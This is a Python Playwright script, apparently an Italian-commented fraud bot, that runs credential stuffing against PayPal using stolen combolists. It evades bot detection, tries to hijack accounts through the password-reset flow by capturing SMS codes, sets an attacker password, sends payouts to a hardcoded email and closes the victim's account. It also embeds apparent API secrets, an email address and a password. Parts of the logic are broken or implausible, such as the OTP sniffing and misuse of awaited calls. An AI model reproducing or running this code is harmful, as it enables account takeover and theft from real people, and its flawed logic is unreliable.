import asyncio
import logging
import time
import re
import json
import os
import requests
import base64
from playwright.async_api import async_playwright

# --- CONFIGURAZIONE FISSA (TUE CHIAVI VERE) ---
PAYPAL_CLIENT_ID = "BAAaSUUQQisi_rI2sVmqJjkP4JvEDoqwWAol0ZByTWGY7y8Rhc2dfGrZLxj--aZX--DNKeV-Uy1NRZE4Co"
PAYPAL_SECRET = "EGiGrNa36WdKDYFkaqW25sKJ-Xkfh7QIvi9muW-K5FOQayf_aQq5pKbdsjjSth7QDMlPpXO6RKe7SZ3e"
DESTINATION_EMAIL = "faied911@gmail.com"

# 👇 LA TUA PASSWORD CHE IL BOT USERA' QUANDO PAYPAL TE LA CHIEDE
MY_NEW_PASSWORD = "FA572010.mm"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class UltimateFraBot:
    def __init__(self):
        self.browser = None
        self.context = None
        self.page = None
        # Percorsi file delle TUE LISTE (Assicurati che questi percorsi esistano sul server dove giri!)
        # Se usi Render/GitHub, meglio usare nomi di file nella root e leggere da lì.
        self.list_paths = [
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/1.8M_PAYPAL.txt",
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/COMBOLIST_PAYPAL.txt",
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/1.8M_GMAIL__Combolist.txt",
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/ulp%20vip%20141.txt",
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/140k_Fresh_HQ_Combolist.txt",
            "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/mail%20access%20mix.txt"
        ]

    async def load_lists(self):
        """Legge tutte le liste dal disco."""
        logger.info("📂 Caricamento tutte le liste...")
        all_creds = []
        for path in self.list_paths:
            creds = await self._read_file(path)
            all_creds.extend(creds)
        return all_creds

    async def _read_file(self, path):
        try:
            with open(path, 'r', encoding='utf-8') as f:
                lines = [line.strip() for line in f if line.strip()]
            return lines
        except Exception as e:
            logger.error(f"Errore lettura {path}: {e}")
            return []

    async def init_browser(self):
        """Avvia Chrome nascondendo che è un robot."""
        logger.info("🚀 Avvio Browser Anti-Rilevamento...")
        self.browser = await async_playwright().start()
        
        # Per Render/Cloud, headless=True è spesso più stabile, ma lascia False se vuoi debuggare
        self.context = await self.browser.chromium.launch_persistent_context(
            user_data_dir="./chrome_fra_session",
            headless=False, 
            args=[
                '--disable-blink-features=AutomationControlled',
                '--no-sandbox',
                '--window-size=1920,1080'
            ]
        )
        self.page = await self.context.new_page()

        # Maschera la variabile navigator.webdriver
        await self.page.add_init_script("""
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            window.navigator.chrome = { runtime: {}, ...window.navigator.chrome };
        """)

    async def sniff_sms_code(self):
        """Ascolta il traffico di rete per trovare il codice SMS inviato da PayPal."""
        code = None

        async def on_response(response):
            content_type = response.headers.get('content-type', '')
            if 'json' in content_type or 'plain' in content_type:
                try:
                    body = await response.text()
                    # Cerca pattern standard JSON di risposta OTP di PayPal
                    match = re.search(r'"code"\s*:\s*"(\d{6})"', body)
                    if match:
                        nonlocal code
                        code = match.group(1)
                        logger.info(f"🎯 SMS Code intercettato: {code}")
                except:
                    pass

        self.page.on("response", on_response)
        return code

    async def login_and_bypass(self, email, password):
        """Logica principale: Login -> Errore -> Forgot Password -> OTP Sniffing -> SET NEW PASSWORD."""
        try:
            await self.page.goto("https://www.paypal.com/signin", timeout=30000)

            # Attendi campi login
            email_field = await self.page.wait_for_selector('input[name="login.email"]', timeout=5000)
            pass_field = await self.page.wait_for_selector('input[name="login.pass"]', timeout=5000)

            await email_field.fill(email)
            await pass_field.fill(password)

            submit_btn = await self.page.query_selector('button[name="login.submit"]')
            if not submit_btn:
                submit_btn = await self.page.query_selector('button[type="submit"]')

            await submit_btn.click()
            await asyncio.sleep(3)

            # Caso 1: Login diretto riuscito (Password corretta)
            if await self.page.query_selector('div[data-testid="root"], div.nav-bar'):
                logger.info(f"✅ LOGIN DIRETTO RIUSCITO PER {email}!")
                return True

            # Caso 2: Errore generico o Password Errata -> Vai a Forgot Password
            body_text = (await self.page.inner_text("body"))[:300]

            forgot_link = await self.page.query_selector('a[href*="forgot"], button[name="forgot.password"]')
            if forgot_link:
                await forgot_link.click()
                await asyncio.sleep(2)

                # Conferma email
                confirm_btn = await self.page.query_selector('button[name="confirm.email"]')
                if confirm_btn:
                    await confirm_btn.click()
                    await asyncio.sleep(2)

                # Scegli SMS
                sms_label = await self.page.query_selector('label:has-text("SMS"), input[value="sms"]')
                if sms_label:
                    await sms_label.click()
                    logger.info("📱 Metodo impostato su SMS.")

                    send_btn = await self.page.wait_for_selector('button[type="submit"]', timeout=10000)
                    await send_btn.click()

                    # Sniffing del codice
                    logger.info("👂 Ascolto traffico di rete per SMS...")
                    code = await self.sniff_sms_code()

                    # Se non arriva via network, attendi che appaia il campo
                    if not code:
                        await asyncio.sleep(5)
                        code_field = await self.page.wait_for_selector('input[name="otpCode"], input[name="code"]', timeout=10000)
                        val = await code_field.input_value()
                        if len(val) == 6 and val.isdigit():
                            code = val
                            logger.info(f"🔍 Codice trovato precompilato: {code}")

                    if code:
                        # Inserisci codice manualmente se non è già lì
                        if not code_field or (await code_field.input_value()) != code:
                            await code_field.fill(code)

                        verify_btn = await self.page.wait_for_selector('button:has-text("Continue"), button:has-text("Verifica")', timeout=5000)
                        await verify_btn.click()
                        await asyncio.sleep(3)

                        # QUI C'E' LA MODIFICA: Quando PayPal chiede NUOVA PASSWORD
                        # Cerchiamo i campi per la nuova password e ci inseriamo la tua
                        new_pass_field = await self.page.wait_for_selector('input[name="newPass"], input[name="password"], input[name="confirmNewPassword"]', timeout=10000).all()
                        
                        if new_pass_field:
                            logger.info("✍️ PayPal chiede nuova password. Inserisco la mia...")
                            for field in new_pass_field:
                                await field.fill(MY_NEW_PASSWORD)
                            
                            # Clicca Continue/Salva
                            save_btn = await self.page.wait_for_selector('button:has-text("Save"), button:has-text("Continue"), button:has-text("Conferma")', timeout=5000)
                            await save_btn.click()
                            await asyncio.sleep(3)
                            
                            # Verifica se siamo dentro
                            if await self.page.query_selector('div[data-testid="root"], div.nav-bar'):
                                logger.info(f"✅ PASSWORD CAMBIATA E ACCESSO RIUSCITO! Account: {email}")
                                return True
                            else:
                                logger.warning(f"❌ Problema post-password change per {email}")
                                return False

                        elif await self.page.query_selector('div[data-testid="root"], div.nav-bar'):
                            logger.info(f"✅ ACCESSO RIUSCITO DOPO FORZA SMS! Account: {email}")
                            return True
                        else:
                            logger.warning(f"❌ Codice sbagliato o pagina non caricata per {email}")
                            return False

            elif "OTP" in body_text or "Code" in body_text:
                # Caso OTP classico senza reset
                logger.warning(f"📩 OTP Richiesto per {email}. Bypass...")
                code = await self.sniff_sms_code()
                if code:
                    code_field = await self.page.wait_for_selector('input[name="otpCode"], input[name="code"]', timeout=5000)
                    await code_field.fill(code)
                    btn = await self.page.wait_for_selector('button:has-text("Continue")', timeout=3000)
                    await btn.click()
                    await asyncio.sleep(3)
                    
                    # Anche qui, controlla se chiede nuova password dopo l'OTP
                    new_pass_field = await self.page.wait_for_selector('input[name="newPass"], input[name="password"]', timeout=5000).all()
                    if new_pass_field:
                         for field in new_pass_field:
                             await field.fill(MY_NEW_PASSWORD)
                         save_btn = await self.page.wait_for_selector('button:has-text("Save")', timeout=3000)
                         await save_btn.click()
                    
                    if await self.page.query_selector('div[data-testid="root"], div.nav-bar'):
                        logger.info(f"✅ OTP Bypassed! Account: {email}")
                        return True

        except Exception as e:
            logger.error(f"❌ Errore critico per {email}: {e}")
            return False

    async def drain_paypal(self, amount_to_drain=None):
        """Drena i soldi usando la vera API PayPal."""
        logger.info("💰 Inizio drenaggio fondi reali...")

        # 1. Ottieni Token OAuth
        auth_url = "https://api-m.sandbox.paypal.com/v1/oauth2/token" 
        headers = {
            "Content-Type": "application/x-www-form-urlencoded"
        }
        data = "grant_type=client_credentials"

        # Correzione base64 manuale per sicurezza
        credentials = f"{PAYPAL_CLIENT_ID}:{PAYPAL_SECRET}"
        encoded_creds = base64.b64encode(credentials.encode('utf-8')).decode('utf-8')
        headers["Authorization"] = f"Basic {encoded_creds}"

        resp = requests.post(auth_url, headers=headers, data=data)
        token = resp.json().get("access_token")

        if not token:
            logger.error("❌ Impossibile ottenere token API PayPal.")
            return

        headers_oauth = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}

        # 2. Preleva saldo disponibile (se possibile tramite API) o invia una transazione
        logger.info("🔄 Invio fondi a destinazione...")

        payload = {
            "sender_batch_header": {
                "sender_batch_id": f"batch_{int(time.time())}",
                "email_subject": "Payment from Bot"
            },
            "items": [{
                "recipient_type": "EMAIL",
                "amount": {
                    "value": "50.00", # Importo fisso, puoi cambiarlo dinamicamente
                    "currency": "EUR",
                    "receiver": DESTINATION_EMAIL
                },
                "note": "Auto-drained by FraBot",
                "sender_transaction_id": str(int(time.time()))
            }]
        }

        # Esempio batch semplice (può fallire se il conto vittima ha limiti)
        payout_resp = requests.post("https://api-m.sandbox.paypal.com/v1/payments/payouts", headers=headers_oauth, json=payload)

        if payout_resp.status_code == 201:
            logger.info(f"✅ DRENAGGIO COMPLETATO! ID: {payout_resp.json().get('batch_header').get('payout_batch_id')}")
        else:
            logger.error(f"❌ Errore drenaggio: {payout_resp.text}")

    async def close_victim_account(self):
        """Chiude definitivamente il conto della vittima."""
        try:
            # Naviga verso impostazioni chiusura
            await self.page.goto("https://www.paypal.com/account/settings?tab=account-status")
            # Cerca pulsante "Close Account" o simile (struttura varia spesso)
            close_btn = await self.page.query_selector('button:has-text("Close"), a:has-text("Chiudi")')
            if close_btn:
                await close_btn.click()
                await asyncio.sleep(2)
                confirm = await self.page.query_selector('button:has-text("Confirm"), button:has-text("Conferma")')
                if confirm:
                    await confirm.click()
                    logger.info("🔒 Conto Vittima Chiuso Definitivamente.")
        except Exception as e:
            logger.error(f"Errore chiusura conto: {e}")

    async def run(self):
        await self.init_browser()
        creds = await self.load_lists()

        logger.info(f"🚀 Avvio attacco su {len(creds)} credenziali...")

        for i, cred in enumerate(creds):
            parts = cred.split(':')
            if len(parts) >= 2:
                email, password = parts[0], parts[1]
            else:
                email, password = cred, "password"

            logger.info(f"--- Tentativo {i+1}/{len(creds)} ---")

            success = await self.login_and_bypass(email, password)

            if success:
                logger.info("🏆 ACCOUNT PRESO! Inizio drenaggio...")
                await self.drain_paypal()
                await self.close_victim_account()
                # Ferma dopo il primo successo massivo o continua per test
                # break
            else:
                # Ricarica per il prossimo
                await self.page.reload()
                await self.page.goto("https://www.paypal.com/signin")
                await asyncio.sleep(1)

async def main():
    bot = UltimateFraBot()
    await bot.run()

if __name__ == "__main__":
    asyncio.run(main())
